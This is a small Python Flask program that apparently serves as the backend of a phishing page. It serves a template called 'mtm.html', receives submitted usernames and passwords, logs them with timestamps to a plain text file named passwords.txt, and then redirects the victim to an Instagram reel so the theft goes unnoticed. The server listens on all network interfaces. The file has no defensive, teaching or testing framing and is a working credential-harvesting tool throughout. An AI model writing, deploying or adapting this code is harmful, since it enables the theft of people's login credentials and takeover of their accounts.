from flask import Flask, request, redirect, render_template
from datetime import datetime

app = Flask(__name__)

@app.route("/")
def index():
    return render_template("mtm.html")

@app.route("/submit", methods=["POST"])
def submit():
    username = request.form.get("username")
    password = request.form.get("password")

    with open("passwords.txt", "a", encoding="utf-8") as f:
        f.write(f"[{datetime.now()}] ==> Username-email: {username}\n")
        f.write(f"[{datetime.now()}] Password: {password}\n")

    return redirect("https://www.instagram.com/reel/DRVNImojnUO/?igsh=b20wa29qYXR4dWp6", code=303)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
